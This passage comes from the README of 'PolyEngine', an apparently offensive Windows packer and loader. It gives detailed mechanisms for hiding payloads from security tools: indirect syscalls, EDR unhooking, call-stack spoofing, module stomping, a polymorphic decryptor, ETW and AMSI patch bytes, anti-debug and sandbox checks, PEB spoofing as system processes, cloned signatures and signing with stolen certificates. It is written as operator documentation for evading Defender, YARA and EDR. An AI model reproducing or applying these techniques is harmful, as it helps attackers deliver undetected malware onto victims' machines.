- **Rich header** — synthesized for the MSVC profile (structurally valid `DanS`..`Rich`+key block, tool-index compids, the stub's own toolset build number, fresh key and entry order per build) and stripped for the other profiles (GNU ld / Borland / NSIS do not emit one, so keeping it would contradict the rename story)
- `MajorLinkerVersion`/`MinorLinkerVersion` rewritten to match the profile (2.40 for GNU ld, 2.25 for Borland; MSVC and NSIS keep 14.x)
- clear `IMAGE_DIRECTORY_ENTRY_DEBUG` + PE checksum (a real checksum is written back at the final Step 13 on every build)
- rewrite POLY island pads (`50 4C 59 A0` … `AF` markers in `PolyIslands.c`, incl. the `g_PolyDecoy` island) with random bytes of the **same length**, then randomize the tag markers themselves — no `PLY` pattern or fixed decoy content survives into the output PE; no PE growth, no reloc fixups

Does not touch HellsHall, spoof globals, or the POLY island tags beyond randomizing them.

</details>

<details>
<summary><b>Indirect Syscalls — HellsHall</b></summary>

All sensitive NT operations (`NtProtectVirtualMemory`, `NtAllocateVirtualMemory`, etc.) go through indirect syscalls rather than the hooked user-mode stubs in the process ntdll:

1. At startup, `Syscalls_Init()` parses process ntdll's Export Directory and collects every `Zw*` function's RVA into a flat table.
2. SSNs are derived by **RVA-ordering** (HellsGate/FreshyCalls variant): all `Zw*` RVAs are sorted; sorted index == SSN. Hook-agnostic by design — works even if EDR hooks have rewritten function prologues, because hooks don't reorder exports.
3. For every parsed `Zw*` entry, a `syscall; ret` (`0F 05 C3`) site is located inside that stub's own bytes (32-byte scan from the stub start), so the SSN, the jump target and the owning function stay paired. A return address that does not belong to the SSN is a kernel-ETW stack-correlation IOC. The 3-byte tail is never touched by userland inline hooks (those patch function entry points), and it lives in MEM_IMAGE memory backed by `ntdll.dll` on disk.
4. All syscalls jump to their paired site; `g_CleanTrampoline` (a `0F 05 C3` inside a non-chained `RUNTIME_FUNCTION`, MEM_IMAGE-backed by `ntdll.dll`) remains only as the fallback for hooked or unusual stubs whose tail bytes were destroyed. EDR hooks at exported Nt* entry points are bypassed; the leaf frame still lands inside `ntdll.dll` (no "unbacked syscall" IOC).

</details>

<details>
<summary><b>Userland Unhooking — <code>--unhook</code></b></summary>

Optional pass that runs once after `Syscalls_Init()` and before any payload-relevant syscall. For each of `ntdll`, `kernel32`, `kernelbase`:

1. `NtOpenSection(\KnownDlls\<dll>)` + `NtMapViewOfSection` — clean image bytes (same shared section the loader originally mapped from, before any EDR could install hooks).
2. Page-by-page `memcmp` of the live `.text` against the clean copy.
3. Where bytes differ (= EDR inline hook): `NtProtect RX→RW`, `memcpy` clean bytes over the hook, `NtProtect RW→RX`.
4. Unmap and close.

This restores normal `ntdll.dll`/`kernel32.dll`/`kernelbase.dll` semantics for any subsequent Win32 call (PEB walks, `LoadLibrary`, etc.). Skipped when `--unhook` is omitted — HellsHall on its own already bypasses all sensitive `Nt*` hooks, so unhooking is opt-in (it's a heavier action with a small risk of breaking unusual hook layouts).

</details>

<details>
<summary><b>Call Stack Spoofing — SilentMoonwalk RSP Pivot</b></summary>

EDRs monitor the thread call stack at the moment a syscall fires to verify the caller chain looks legitimate. PolyEngine defeats this with a **SilentMoonwalk-style RSP pivot** — no hardware breakpoints, no VEH handler, no exceptions:

1. `StackSpoof_Init()` scans ntdll's `.text` (and any other `IMAGE_SCN_MEM_EXECUTE` section) for two gadgets:
   - **Gadget 1** — `add rsp, imm8; ret` (`48 83 C4 XX C3`) inside a function whose `UNWIND_INFO` advertises a matching `imm8` alloc delta. Constrained to `imm8 < 0x20` so the chain doesn't collide with forwarded stack args.
   - **Gadget 2** — `jmp rbx` (`FF E3`), located in any executable section by raw byte scan, but only accepted if the matching site sits inside a `RUNTIME_FUNCTION` whose `UNWIND_INFO` parses cleanly. The function's `allocDelta` determines where `RtlUserThreadStart` is planted on the synthetic stack, so a gadget without a matching runtime function would break the EDR-visible chain. Jumping into the middle of a longer instruction is fine — the CPU decodes `FF E3` from the gadget address regardless of the preceding byte.
2. `StackSpoof_Init()` builds a pool of 1–3 complete synthetic-stack configs, each laid out so the trampoline's `ret` walks gadget1 → gadget2 → back to the loader's continuation point, with `RtlUserThreadStart` planted further down as the apparent thread root. On every syscall `StackSpoof_CopyRandomConfig()` picks one with `rdtsc` and copies it into `g_SpoofSyntheticStack`.
3. Every call to `HellsHallSyscall` (when spoofing is enabled) does `push rbx; lea rbx, AfterJmpPoint; mov [g_SpoofSavedRsp], rsp; lea rsp, g_SpoofSyntheticStack; jmp r11`. The kernel sees an RSP pointing into the synthetic stack, anchored in legitimate ntdll code.
4. Stack-based syscall arguments (5..10) are forwarded from the caller's frame to the synthetic stack at offsets `0x28..0x50` *before* the pivot — without this, the kernel would read gadget addresses as arguments and return `STATUS_ACCESS_VIOLATION`.
5. After the syscall, gadget2's `jmp rbx` lands on `AfterJmpPoint`, which restores RSP from `g_SpoofSavedRsp`, pops `rbx`, and returns to the loader.
6. `StackSpoof_Cleanup()` clears `g_SpoofEnabled` so the payload's own threads see real return addresses.

</details>

<details>
<summary><b>Module Stomping / Module Overloading</b></summary>

Instead of `VirtualAlloc(RWX)`, the polymorphic decryptor executes inside the `.text` section of a legitimately loaded Windows DLL. No RWX memory is ever allocated.

**Stomping (default — `LoadLibraryW`, DLL appears in PEB LDR):**

1. `ModuleStomp_Alloc()` iterates the three DLLs selected by `--preset`. DLL indices are stored in `.rsrc`; the stub decodes the XOR-0x5A name tables (`k_dll_0..10`) at runtime.
2. `FindStompSite()` picks the largest non-chained `RUNTIME_FUNCTION` that is at least `mutatedStubSize` bytes; the fallback is the first executable section. The decryptor's RIP therefore stays inside a coherent unwind entry, and the COW footprint is ~200 bytes of one function instead of a payload-sized span.
3. Original `.text` bytes are saved to a private `RW` buffer before touching the section.
4. The decryptor stub (only) is copied into the stomped region. The payload blob stays in a **separate** `RW` allocation (`pEncryptedPayload`).
5. `NtProtect RW → RX`: the stomped region becomes executable. The payload allocation remains `RW` — decryptor receives its address in `RCX` (Windows x64 ABI first argument).
6. Decryptor runs, decrypts `pEncryptedPayload` in-place. `NtProtect RX → RW` immediately after return.
7. Region is wiped, original bytes are restored, section is set back to `PAGE_EXECUTE_READ`.

**Overloading (`--overload` — `NtCreateSection(SEC_IMAGE)` + `NtMapViewOfSection`, NOT in PEB LDR):**

- Same save/restore pattern and no-RWX invariant as stomping.
- DLL is mapped directly from the raw file handle — never appears in `PEB.Ldr`, defeating tools that enumerate loaded modules.
- After use: `NtUnmapViewOfSection` discards COW private pages, removing all evidence of the write.

**Result in both cases:** memory region is `MEM_IMAGE` backed by the DLL's file on disk — memory scanners see a legitimate image mapping, not an anonymous `VirtualAlloc` region.

**Payload image backing - `--payload-stomp` (opt-in):** instead of a private `NtAllocateVirtualMemory` RX image, map a pool DLL with `NtCreateSection(SEC_IMAGE)`, zero the header page and every section's `.bss` tail, copy the payload into it and run from `MEM_IMAGE` backed by a System32 DLL. `VirtualQuery` on the payload base then reports `MEM_IMAGE` instead of `MEM_PRIVATE`, removing the private-RX heuristic. If no host is large enough the loader falls back to the private allocation and records `OPSEC_DIAG_PAYLOAD_STOMP_FALLBACK`.

</details>

<details>
<summary><b>Polymorphic Decryptor — MutationEngine</b></summary>

Each build produces a unique x64 ASM decryptor from a 34-byte template (the mutated output is variable-length), never identical to any prior build:

- **NOP / junk insertion** — random NOP/junk instructions between functional instructions, drawn from a 22-entry pool spanning RBX/R10/R11/R12/R13 (PUSH/POP, XCHG, TEST, MOV self-copy)
- **Fixed register contract** — AL/R9/RDX/RCX are not randomized: RCX is the caller-supplied payload pointer (Windows x64 ABI), which keeps the decryptor position-independent without a `lea rcx,[rip+disp]` and avoids RWX
- **Instruction substitution** — each cipher step emitted in one of three semantically equivalent variants (XOR: `xor al, k` / `mov bl, k; xor al, bl` / `not al; xor al, ~k`; SUB: `sub al, k` / `add al, 256-k` / `neg al; add al, k; neg al`)
- **Loop counter variants** — `inc r9` randomized between `inc r9`, `add r9,1`, `lea r9,[r9+1]`; comparison swapped between `cmp rdx,r9` and `cmp r9,rdx`
- **Block permutation** — 4 independent setup blocks (payload length in RDX; R9/R10/R11 cleared) reordered via Fisher-Yates shuffle (24 possible orderings)
- **XOR key order swap** — random `xorSwapped` flag flips outer key application order; encryptor and decryptor are generated together from the same per-build flag

The CompoundEncrypt cipher (XOR→ROL→ADD→XOR on each byte) maps cleanly to the four-instruction decryptor template. The MutationEngine emits a different variant combination for every step, making static signature matching of the decryptor loop infeasible.

</details>

<details>
<summary><b>Encryption Stack</b></summary>

| Layer | Algorithm | Key source |
|---|---|---|
| Outer | XTEA-CTR (128-bit) | Runtime-derived base XOR per-build `CryptGenRandom` salt |
| Inner | CompoundEncrypt (XOR+ROL+ADD+XOR) | Per-build `__rdtsc`-seeded compound key, embedded in decryptor stub |

**Outer XTEA key derivation** (`Xtea_DeriveKey`): the 128-bit key is built at runtime from arithmetic on irrational-number constants (φ, √2, √3, √5, √10 scaled to 32 bits). All five seed constants are themselves split into `volatile` XOR pairs (`A ^ B`) so no plaintext irrational constant appears as a 4-byte immediate — recovery requires running the derivation. No contiguous 16-byte key blob exists in the binary. The final key is `derived_base XOR key_salt`, where `key_salt` is 16 bytes of `CryptGenRandom` output stored in `.rsrc` — every build produces a unique keystream.

**Dynamic magic (no static YARA anchor):** the `.rsrc` metadata block ends with `magic = key_salt[0]^key_salt[1]^key_salt[2]^key_salt[3]`. The Stub locates the block by scanning backwards and verifying this invariant - there is no fixed metadata magic for a YARA rule to anchor on.

</details>

<details>
<summary><b>TLS Callback Anti-Debug</b></summary>

The Windows Loader invokes the callback registered in `_tls_used.AddressOfCallBacks` **before `AddressOfEntryPoint`** receives control — before any payload is in memory. At that moment the environment is probed with zero external API dependencies (only CPU intrinsics and direct PEB reads):

| Check | PEB / Heap field | Detection condition |
|---|---|---|
| BeingDebugged | `PEB+0x002` | any Win32 debugger attached |
| NtGlobalFlag | `PEB+0xBC` (x64) | bits `0x70` set by ntdll under a debugger |
| Heap Flags | `ProcessHeap+0x70` (x64) | value != 2 (HEAP_GROWABLE) |
| Heap ForceFlags | `ProcessHeap+0x74` (x64) | value != 0 |

On detection the callback does **not** crash: it sets `g_TlsDebugDetected` (a single `.data` flag, no API calls, no `__fastfail`). `EntryPoint` reads the flag right after the metadata is parsed and exits with `Loader_Die(45)` — same observable outcome as a normal termination, without a `c0000409` dump that would be a signature of this loader.

Disable with `--disable tls`: the bit lives in the metadata and is honoured at runtime, so the same stub binary covers both behaviours — nothing is patched at pack time.

</details>

<details>
<summary><b>ETW Patching</b></summary>

`Opsec_PatchEtw()` writes a 3-byte no-op to the first bytes of **every event-writing export** in the process ntdll: `EtwEventWrite`, `EtwEventWriteEx`, `EtwEventWriteFull`, `EtwEventWriteString`, `EtwEventWriteTransfer` and `EtwEventWriteNoRegistration`. `EtwEventWrite` is the primary (failure aborts the step); the others are best-effort. `StartScenario`/`EndScenario` are left alone.

```asm
; After patch:
33 C0    xor eax, eax   ; return STATUS_SUCCESS (0)
C3       ret
```

Applied through `NtProtectVirtualMemory` (via HellsHall + Moonwalk RSP pivot). A separate `pPage` variable holds the base address for `NtProtect` (the kernel may round it to a page boundary); `pEtw` is preserved for the actual byte write.

</details>

<details>
<summary><b>AMSI Patching</b></summary>

`Opsec_PatchAmsi()` writes a 6-byte stub over `AmsiScanBuffer` in the in-process `amsi.dll`:

```asm
; After patch:
B8 57 00 07 80   mov eax, 0x80070057   ; E_INVALIDARG
C3               ret
```

Callers treat `E_INVALIDARG` as "bad input", not "malicious" — no alert path fires. Applied through the same HellsHall NtProtect RX→RW→RX pattern as the ETW patch, immediately after it in every `POLY_VARIANT` order.

**Two gates before it fires.** Builder sets `PAYLOAD_FLAG_AMSI_PATCH` only when the payload carries a COM descriptor directory (a .NET assembly) or when `--amsi` forces it — a native payload gains nothing from the patch and the write itself is what Defender signatures (`Behavior:Win32/AMSI_Patch_T.B12/B13`). Then, at runtime, `amsi.dll` must already be loaded into the process by AV/Defender before `EntryPoint` runs. If it is *not* present, the patch is skipped entirely — the loader never calls `LoadLibrary("amsi.dll")`, because an on-demand load would leave a fresh, timestamped IOC in the PEB LDR list. Soft-fail: a failed patch never kills payload delivery. Disable outright with `--disable amsi`.

</details>

<details>
<summary><b>Block non-Microsoft DLLs — blockdlls</b></summary>

Right after payload extraction (before evasion checks), when `--blockdlls` is given, `Loader_BlockDlls()` sets `SetProcessMitigationPolicy(ProcessSignaturePolicy, MicrosoftSignedOnly)`. From that point the OS refuses to load any DLL that is not Microsoft-signed **into the loader process** — EDR userland agents injected via `LoadLibrary` (in-process scanners, hooking DLLs) are turned away. The policy is one-way and survives for the process lifetime; it covers both the module-stomp DLLs (all System32, MS-signed) and anything the payload later loads.

Two implementation notes:
- The API is resolved from **kernelbase.dll**, never kernel32: kernel32 forwards `SetProcessMitigationPolicy` through an API-set contract, and kernelbase holds the real export. This keeps the security-critical call independent of API-set resolution.
- `DynamicCodePolicy` is deliberately **not** set — it would kill the loader's own module-stomping writes.

**Tradeoff:** payloads that `LoadLibrary` non-Microsoft-signed DLLs (custom plugin DLLs dropped next to the output, third-party dependencies) will fail those loads. The policy is itself a detectable process mitigation, so it is **opt-in** via `--blockdlls` (default off; `--disable blockdlls` remains as a compatibility no-op). `Get-ProcessMitigation` does not display runtime-set signature policy (cmdlet blind spot) — verify via the API return value or by attempting an unsigned `LoadLibrary`.

</details>

<details>
<summary><b>Entropy shaping — nibble-to-text payload resource</b></summary>

A raw XTEA blob sits at ~7.99 bits/byte — the classic *high-entropy resource* heuristic that static scanners flag instantly. `Engine/EntropyCodec.c` maps every byte to **two symbols of a 24-symbol alphabet** drawn from a 37-symbol pool (`a-z` + `0-9` + space), between the XTEA pass (Builder Phase 8.5) and the `.rsrc` write. The alphabet is **per-build**, not a compile-time constant: `EntropyDeriveAlphabet` draws the subset via partial Fisher-Yates, seeded by `key_salt` (a fixed alphabet would be a cross-sample fingerprint — one charset-regex retro-hunt would match every build):

- `.rsrc` payload entropy drops from ~7.8 to **~4.58 bits/byte**, visually and statistically indistinguishable from text/config data — and unlike the older 16-lowercase-letter codec it contains digits and spaces, so a `[a-z]{4096,}` regex no longer matches the whole resource
- cost: 2x resource size
- `metadata.blobSize` keeps the **decoded** size; the resource physically holds `blobSize*2` encoded bytes immediately before the metadata block
- Stub derives the identical alphabet from `key_salt` in the metadata and decodes in `GetPayloadFromResource` (`EntropyDecode`, 256-byte reverse table on stack) into the same RW buffer XTEA then decrypts in place — no extra allocation, no crypto change

</details>

<details>
<summary><b>Decoy import directory — synthetic .idata</b></summary>

The CRT-free stub has an **empty import directory** — and a GUI-subsystem exe with zero imports is as much of a packer tell as a suspicious one. (`RtlAddFunctionTable`, `AllocConsole`, `GetConsoleWindow`, `ShowWindow` are all lazy-resolved via `GetProcAddressH` at their RunPE call sites, so the old "console-hider trio + SEH registration" import set is gone.)

`Engine/DecoyImports.c` (Builder Phase 11.5) appends a synthetic `.idata` section to the packed output: one `kernel32.dll` descriptor carrying the **73-entry import profile a real static-UCRT MSVC x64 binary always pulls in** — security cookie, x64 unwinder (`RtlCaptureContext`, `RtlVirtualUnwind`, `RtlUnwindEx`), terminate/GS path, CRT locks, heap, TLS/FLS, locale, startup/env and stdio. The set was measured, not invented: rebuilding the same program with `/O1`, `/O2`, `/GL` and with extra app-level API calls yields the same 73 entries, because the static UCRT's initialiser drags the whole locale+stdio chain in; `/MTd` only adds four. `Hint` fields are the live kernel32 `AddressOfNames` index — `LdrpSnapIAT` probes by that index first, and no linker emits an all-zero hint table. `NumberOfSections` / `SizeOfImage` / `SizeOfInitializedData` / `DataDirectory[IMPORT]` / `[IAT]` are updated. The decoys are never called; the loader fills the IAT with real addresses at load time as usual.

Known residual: no `.text` site references any `__imp_*` slot, so an analyst counting xrefs sees zero uses. Fixing that requires re-linking the stub with dead call sites (inserting bytes shifts `.text` and every `.pdata`/`.xdata` RVA), not a post-link patch.

**Pipeline position matters:** Phase 11.5 runs *after* the last `BeginUpdateResource`/`EndUpdateResource` cycle (Phases 10/10.5/11) because `UpdateResource` relocates sections on `.rsrc` growth and fixes up only the RESOURCE and BASERELOC directories — an import directory planted earlier ends up with a stale RVA. It runs *before* signing (Phase 12) so the signature covers it, and is skipped when a cert table already exists (`--clone-meta` path — appending past `WIN_CERTIFICATE` would invalidate the cloned cert).

</details>

<details>
<summary><b>PEB Spoofing</b></summary>

`Opsec_SpoofPeb()` rewrites:
- `PEB.ProcessParameters->ImagePathName` and `CommandLine` — full path visible in process listings / CRT argument parsing
- the main module's `LDR_DATA_TABLE_ENTRY.BaseDllName` and `FullDllName` — module enumerators (System Informer, EDR sensors) and `GetModuleFileNameW(NULL)`
- `PEB.BeingDebugged = 0`, `PEB.NtGlobalFlag = 0` — anti-debug flags
- `ProcessHeap.Flags = 2`, `ProcessHeap.ForceFlags = 0` — heap debug flags

`RunPE` intentionally does **not** rewrite the main LDR entry's `DllBase`/`SizeOfImage`: `LdrpModuleBaseAddressIndex` keys on those fields live, so changing them desyncs `RtlPcToFileHeader` / `GetModuleHandleExW(FROM_ADDRESS)`. The names are spoofed and the payload base is exposed through `PEB->ImageBaseAddress`; enumerators may still see the packed image's base/size under the fake name.

The spoof filename is set via `--spoof-name`. If omitted, Builder picks randomly from a pool of 9 common System32 processes (`RuntimeBroker.exe`, `SgrmBroker.exe`, `WmiPrvSE.exe`, `SearchIndexer.exe`, `taskhostw.exe`, `spoolsv.exe`, `wlrmdr.exe`, `WMPDMC.exe`, `hvix64.exe`) using `CryptGenRandom`.

</details>

<details>
<summary><b>Sandbox & Anti-Analysis Checks</b></summary>

`Evasion_RunChecks()` runs before any syscall initialization and uses only the Win32 API layer. Checks are individually toggleable via `--disable`.

**Hard checks** — a single positive triggers immediate exit:

| Check | Method | What it detects |
|---|---|---|
| `debugger` | `PEB.BeingDebugged`, `PEB.NtGlobalFlag`, `ProcessHeap` flags, `NtQueryInformationProcess(ProcessDebugPort)` | Win32 debugger attached |
| `api-emu` | `RtlComputeCrc32(seed, NULL, 0)` — must equal seed | API emulation that returns wrong results |
| `exec-ctrl` | Named semaphore (`wuauctl` by default, configurable) — `ERROR_ALREADY_EXISTS` | Second execution of the sample |
| `sleep-fwd` | `Sleep(ms)` + `GetTickCount64` delta, threshold = 90% of `ms` | Sandbox that fast-forwards `Sleep` calls |

**Soft checks** — 2 or more positives required to exit (reduces false positives):

| Check | Threshold | What it detects |
|---|---|---|
| `uptime` | system uptime < N minutes (default: 2) | Freshly spawned sandbox VM |
| `cpu` | logical processor count < 2 | Low-spec sandbox |
| `screen` | screen width ≤ 1024 px | 800×600 / 1024×768 sandbox resolutions |
| `files` | `HKCU\...\Explorer\RecentDocs` subkey count < 5 | Clean / fake user profile |

**Timing delay:**

`Evasion_HammerDelay()` burns real wall-clock time via `VirtualAlloc/VirtualFree` pairs timed by `GetTickCount64`. The duration is configurable via `--hammer-s` (default: 3 seconds). Sandbox time-accelerators cannot fast-forward allocator round-trips, making this effective against sleep-fast-forward evasion that bypasses the `sleep-fwd` check.

</details>

<details>
<summary><b>API Hashing — Djb2</b></summary>

All Windows API names are replaced at compile time with precomputed Djb2 hashes stored as `g_Hash_*` globals. `GetProcAddressH()` walks the export directory and hashes each exported name until a match is found — no plaintext API string appears in the import table or `.data`.

**Forwarded exports:** on Win10/11 many kernel32 exports are forwarders (`InitializeCriticalSection` → `NTDLL.RtlInitializeCriticalSection`, `ExitThread` → `NTDLL.RtlExitUserThread`) — their EAT entries point at `MODULE.Function` ASCII strings inside the export directory, not code. Both `GetProcAddressH` and RunPE's `RunPE_GetExport` detect forwarder RVAs (inside the export directory range) and follow them to the target module's EAT, so payloads (e.g. MinGW CRT init calling `EnterCriticalSection`) never end up executing a string as code.

**API-set contracts:** `GetProcessMitigationPolicy` is forwarded by kernel32 to `api-ms-win-core-processthreads-l1-1-1` (37-char module name). The loader's API-set schema maps that virtual name to KERNELBASE/KERNEL32; walking the returned module's own EAT would loop on the same forwarder. Both `RunPE_FollowForwarder` and `GetProcAddressH` detect `api-ms-win-*`/`ext-ms-*` targets, map them with `LoadLibraryW` (hashed) and resolve the contract through `GetProcAddress` on the API-set handle; module-name buffers are 96 bytes to cover the contract names.

</details>

<details>
<summary><b>Identity cloning — <code>--clone-meta</code></b></summary>

Optional Phase 11 post-build step that copies three cosmetic attributes from a donor PE into the already-built output. Runs after `BuildInfectedPE` (which rewrites `.rsrc` entirely — anything written earlier would be lost) and before `SignPeWithPfx` (which overwrites the cert directory with a real signature if `--pfx` is also given).

**`CloneMeta_CopyResources`** loads the donor as a flat data file (`LOAD_LIBRARY_AS_DATAFILE` — deliberately *without* `LOAD_LIBRARY_AS_IMAGE_RESOURCE`, which activates MUI resource redirection on system files and routes `RT_GROUP_ICON` lookups to a language satellite `.mui` that contains no icons). `RT_VERSION` is enumerated via `EnumResourceLanguagesA` to collect all language IDs; each variant is written with `UpdateResourceA`. For `RT_GROUP_ICON`, the lowest integer-ID group is selected (the one Explorer uses for the shell icon by convention). `FindResourceA` is not used for the actual data lookup — it fails with `ERROR_RESOURCE_NAME_NOT_FOUND` (1813) on `LOAD_LIBRARY_AS_DATAFILE` handles even for resources that `EnumResourceNamesA` just found, because the `LANG_NEUTRAL` fallback path is broken in datafile mode. Instead, `EnumResourceLanguagesA` extracts the exact `LANGID` stored in the donor, then `FindResourceExA` uses it directly. All `UpdateResourceA` calls open the output PE with `BeginUpdateResourceA(FALSE)` — the merge flag preserves the existing `.rsrc` payload entry from Phase 10.

**`CloneMeta_CopyCertDirectory`** reads the donor into a flat buffer via `ReadFileToBuffer`, parses the DOS → NT headers (supporting both x86 and x64 donors via `OptionalHeader.Magic` dispatch), and extracts `DataDirectory[IMAGE_DIRECTORY_ENTRY_SECURITY]`. That directory entry uses a **file offset** (not an RVA) — it is the only PE data directory where `VirtualAddress` is a raw byte offset into the file. The cert blob is appended at 8-byte-aligned EOF (WIN_CERTIFICATE alignment requirement), the target's SECURITY directory entry is patched in-place, then `MapFileAndCheckSumA` (from `imagehlp.lib`) recomputes the PE checksum. The write handle is **closed before calling `MapFileAndCheckSumA`** — `MapFileAndCheckSumA` opens its own internal handle and would fail with a sharing violation if the caller holds an exclusive write handle — then re-opened briefly to write just the 4-byte checksum at the computed file offset.

</details>

<details>
<summary><b>Authenticode signing — <code>--pfx</code></b></summary>

Optional post-build step. When `--pfx` is supplied, Builder signs the packed output via `mssign32!SignerSignEx2` (resolved at runtime — no link-time `mssign32` dependency, no `signtool.exe` on the operator workstation). Signing runs as Phase 12, after `BuildInfectedPE` (10) and the later resource phases (10.5, 11, 11.5), because writing the signature rewrites `IMAGE_DIRECTORY_ENTRY_SECURITY` and recalculates the PE checksum; any later resource edit would invalidate the signature.

The PFX is imported with `PKCS12_NO_PERSIST_KEY | PKCS12_PREFER_CNG_KSP | PKCS12_INCLUDE_EXTENDED_PROPERTIES`. `NO_PERSIST_KEY` keeps the private key resident in memory only — no key container file written under `%APPDATA%\Microsoft\Crypto`, which would otherwise tie the operator's workstation to the signed sample. `PREFER_CNG_KSP` is required for modern PFXs (PowerShell `New-SelfSignedCertificate`, OpenSSL ≥3.x); without it `SignerSignEx2` fails with `NTE_BAD_TYPE` (`0x8009000A`). Digest is SHA-256.

`--ts-url` is opt-in. RFC 3161 timestamping sends an HTTP request to the timestamp authority, which logs the requester IP plus the signing moment, and embeds that moment into the signature blob inside the PE. Skip the flag for fully air-gappable signing; use it only when the signature must outlive the cert's lifetime (e.g. stolen / short-lived code-signing certs that will be revoked).

</details>

---

## .rsrc Metadata Block Layout

Resource payload is **not** fixed at ID 101. At pack time Builder:

1. Draws a `WORD` RT_RCDATA ID via `CryptGenRandom` in range `0x0100..0x7EFF` — nothing in the stub is patched, the ID only has to be unique in the output
2. Runs `StubMorph_Apply` on the stub image
3. Writes `UpdateResource(RT_RCDATA, id)` = `[EntropyCodec-shaped XTEA blob (blobSize*2 bytes) | PAYLOAD_METADATA (280 bytes)]`

At runtime Stub enumerates `RT_RCDATA` with `EnumResourceNamesW` and takes the only entry (CloneMeta never copies RCDATA, so there is exactly one). The metadata block is located by scanning backwards from the end of the resource (up to 128 bytes, tolerating `UpdateResource` alignment padding) and verifying `magic == XOR(key_salt[0..3])`. `Builder.exe --verify <file>` checks the same invariant offline.

<details>
<summary>Field-by-field layout</summary>

```
[EntropyCodec-shaped XTEA blob — blobSize*2 bytes, ~4.58 bits/byte]
[key_salt        : 16 bytes]  per-build random XTEA salt (4 x DWORD)
[dll_idx0        :  1 byte ]  index into the stub's XOR-encoded DLL pool (target 1)
[dll_idx1        :  1 byte ]  index into the stub's XOR-encoded DLL pool (target 2)
[dll_idx2        :  1 byte ]  index into the stub's XOR-encoded DLL pool (target 3)
[pad             :  1 byte ]  alignment (0x00)
[origSize        :  4 bytes]  original decompressed PE size (ULONG)
[stubSize        :  4 bytes]  mutated ASM decryptor size (DWORD)
[blobSize        :  4 bytes]  DECODED XTEA blob size (DWORD); resource holds blobSize*2 encoded bytes
[exportHash      :  4 bytes]  Djb2(exportName, key_salt[0]); 0 = none
[exportArg       : 128 bytes] null-terminated export argument string (zero-padded)
[spoof_exe       :  64 bytes] ASCII filename for PEB spoof (zero-padded)
[semaphore_name  :  32 bytes] exec-ctrl semaphore name; empty = default "wuauctl" (zero-padded)
[sleep_fwd_ms    :  4 bytes]  sleep-fwd check duration (ms); 0 = default 500
[uptime_min      :  4 bytes]  uptime threshold (minutes); 0 = default 2
[hammer_ms       :  4 bytes]  API-hammer delay (ms); 0 = default 3000
[flags           :  4 bytes]  OPSEC_FLAG_* + EVASION_FLAG_* + PAYLOAD_FLAG_* bitmask
[magic           :  4 bytes]  key_salt[0]^key_salt[1]^key_salt[2]^key_salt[3]
──────────────────────────────
Total: 280 bytes  (kMagicOffset = 276)
```

`flags` bits (see `Engine/OpsecFlags.h`): OPSEC 0–5, evasion/unhook 6–16, `PAYLOAD_FLAG_IS_SHELLCODE` (17), `OPSEC_FLAG_NO_AMSI` (18), `OPSEC_FLAG_NO_BLOCKDLLS` (19), `OPSEC_FLAG_SHOW_CONSOLE` (20), `PAYLOAD_FLAG_AMSI_PATCH` (21), `OPSEC_FLAG_PAYLOAD_STOMP` (22), `OPSEC_FLAG_UNHOOK_ALL` (23).

No fixed value exists anywhere in the block — every field is either random (key_salt, magic) or build-specific. The RT_RCDATA ID is also per-build. YARA cannot anchor on a static byte sequence or a fixed resource ID.

**Loader exit codes (Release):** all loader failure paths exit with code `0` via `LOADER_EXIT` (`Stub/Common.h`). Debug builds keep distinct codes for step diagnosis. Evasion detections already exit 0.

</details>

---

## Module Stomping DLL Pool

Builder `--preset` selects 3 DLL indices stored in `.rsrc`. Stub decodes the names from the XOR-0x5A tables at runtime — no DLL name appears in the payload or metadata.

<details>
<summary>DLL pool table</summary>

| Index | DLL | Group |
|---|---|---|
| 0 | xpsservices.dll | PRINT |
| 1 | msi.dll | PRINT |
| 2 | dbghelp.dll | PRINT |
| 3 | winmm.dll | MEDIA |
| 4 | dxgi.dll | MEDIA |
| 5 | oleaut32.dll | MEDIA |
| 6 | winhttp.dll | NETWORK |
| 7 | wtsapi32.dll | NETWORK |
| 8 | wlanapi.dll | NETWORK |
| 9 | bcrypt.dll | (RANDOM-only) |
| 10 | mshtml.dll | WEB (~17 MB `.text`) |

Index 9 (`bcrypt.dll`) is reachable only via `--preset RANDOM`; index 10 (`mshtml.dll`) only via `--preset WEB`. Builder verifies at build time that at least one of the three selected DLLs has an executable section large enough for the mutated decryptor (~100 bytes), and warns if none qualify.

</details>

---

## Project Structure

<details>
<summary>File tree</summary>

```
PolyEngine/
├── Builder/                 — packer CLI (links selected Engine units)
│   ├── Builder.cpp          — CLI, ResolveStubPath (stub_v* pool), pipeline orchestration
│   ├── CloneMeta.cpp/h      — VERSIONINFO + icon + cert directory (--clone-meta)
│   ├── PeSigning.cpp/h      — Authenticode via mssign32!SignerSignEx2 (--pfx)
│   └── UacManifest.cpp/h    — RT_MANIFEST requireAdministrator (--uac) / default asInvoker
├── Engine/                  — shared sources (subset linked into Builder and/or Stub)
│   ├── Compression.c/h      — LZNT1 compress (Builder) / decompress helpers
│   ├── Crypto.c/h           — CompoundEncrypt inner cipher (XOR+ROL+ADD+XOR)
│   ├── DecoyImports.c/h     — synthetic benign .idata for the packed output (Builder Phase 11.5)
│   ├── DecryptorStub.asm    — 34-byte polymorphic decryptor template
│   ├── EntropyCodec.c/h     — nibble→text entropy shaping of the .rsrc payload (Builder + Stub)
│   ├── MutationEngine.c/h   — per-build ASM decryptor mutation (Builder)
│   ├── NtApi.c/h            - NT pointer table (NtApi.c Builder-side; Stub binds via StubNtApi.c/HellsHall)
│   ├── OpsecFlags.h         — OPSEC_FLAG_* + EVASION_FLAG_* + PAYLOAD_FLAG_* bits
│   ├── PeBuilder.c/h        — PAYLOAD_METADATA (280 B) + .rsrc inject (random RCDATA id, no stub patching)
│   ├── StubMorph.c/h        — pack-time PE morph: timestamp, section-name profiles, Rich strip, island+tag randomize (Builder only)
│   ├── RunPE.c/h            — in-process PE map (IAT incl. forwarded exports, relocs, DllMain / EXE EP)
│   └── Xtea.c/h             — XTEA-CTR + irrational-constant key derivation
├── Stub/                    — CRT-free runtime; Release|x64 → stub_v0.bin .. stub_v19.bin
    ├── Stub.cpp             — EntryPoint → Loader_* phases; POLY_VARIANT OPSEC order
    ├── PolyIslands.c        — marker-bracketed NOP pads + per-variant decoy blob
    ├── ApiHashing.cpp/h     — Djb2 hash cache, GetProcAddressH, GetModuleHandleH
    ├── Common.c/h           — custom_memcpy/memset/memcmp; LOADER_EXIT (Release→0)
    ├── Evasion.cpp/h        — HammerDelay + RunChecks (sandbox / debugger)
    ├── HellsHall.asm        - indirect syscall + Moonwalk RSP pivot (ABI/layout deny-list; shapes vary with POLY_SEED)
